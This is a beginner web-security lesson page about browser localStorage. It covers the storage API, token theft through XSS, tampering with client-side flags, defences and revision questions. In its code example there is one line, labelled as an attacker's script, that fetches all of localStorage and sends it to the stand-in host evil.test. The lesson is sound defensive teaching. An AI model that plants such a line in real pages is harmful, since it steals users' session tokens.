---
{
  "domain": "b5-web-technologies-and-web-security",
  "subject": "HTTP",
  "title": "Local storage",
  "difficulty": "beginner",
  "importance": "core",
  "tier": "full",
  "order": 139,
  "prerequisites": [],
  "subtopics": [],
  "alsoIn": [],
  "related": [
    "session-storage",
    "browser-storage-security",
    "cookies",
    "cross-site-scripting-xss"
  ],
  "written": true,
  "lastReviewed": "2026-12-04",
  "commands": [
    "curl"
  ],
  "tools": [
    "browser-devtools",
    "burp-suite"
  ],
  "roles": [
    "web-application-penetration-tester",
    "application-security-engineer",
    "penetration-tester",
    "secure-code-reviewer",
    "web-security-specialist"
  ],
  "references": [
    {
      "title": "MDN: Window.localStorage",
      "url": "https://developer.mozilla.org/en-US/docs/Web/API/Window/localStorage",
      "kind": "official"
    },
    {
      "title": "OWASP HTML5 Security Cheat Sheet (Web Storage)",
      "url": "https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html",
      "kind": "official"
    },
    {
      "title": "MDN: Web Storage API",
      "url": "https://developer.mozilla.org/en-US/docs/Web/API/Web_Storage_API",
      "kind": "official"
    }
  ]
}
---
## In plain words

`localStorage` is a small notebook the browser keeps for each website, saved on your computer. The site's JavaScript can write and read it, and it **stays after you close the browser**. It is convenient, but anything in it can be read by any script running on that site, including an attacker's script after XSS.

## Definition

localStorage is a Web Storage API that stores key/value string pairs per origin with no expiry, accessible by JavaScript on that origin and not sent automatically with HTTP requests.

## Why it matters

Developers sometimes store login tokens (like JWTs) in localStorage. If the site has any XSS, the attacker's script reads and steals the token. Cookies can be marked `HttpOnly`; localStorage cannot.

## Core concepts

- **Per origin**: `https://a.test` and `https://b.test` have separate storage.
- **Persistence**: stays until cleared by the app or user.
- **API**: `localStorage.setItem("k","v")`, `getItem`, `removeItem`.
- **Not sent to the server automatically**, unlike cookies.
- **Strings only**, about 5 MB.
- **Shared by all pages on the same origin**, including every path and any script.

## How it works

```javascript
localStorage.setItem("theme", "dark");
console.log(localStorage.getItem("theme"));   // "dark"
// attacker script after XSS:
fetch("https://evil.test/c?d=" + btoa(JSON.stringify(localStorage)));
```

## Worked example: inspect storage

1. Open DevTools, Application tab, Local Storage.
2. List keys on a site you use. Look for tokens, user IDs, flags like `isAdmin`.
3. Edit a value (for example `role`) and reload. If the UI changes, the app trusts client-side data, and the server must still enforce roles.

## Attack scenarios

- Token theft after XSS.
- Tampering with client-side flags.
- Sensitive data left on shared computers.
- Other sites on the same origin reading your data.

## Common mistakes

- Storing secrets or long-lived tokens.
- Trusting values read back from storage.
- Using the same origin for unrelated apps.

## Defences

- Do not store tokens or personal data in localStorage; prefer `HttpOnly`, `Secure`, `SameSite` cookies for sessions.
- Treat stored values as untrusted input.
- Clear data at logout.
- Prevent XSS with encoding and CSP.

## Practical exercises

1. List the localStorage keys of three sites and classify each as harmless or sensitive.
2. Write the one-line difference between cookies and localStorage.

## Revision questions

1. How long does localStorage keep data?
2. Why is it risky for tokens?
3. Is it sent to the server automatically?
4. What does origin mean for storage?
5. What is a safer place for a session token?
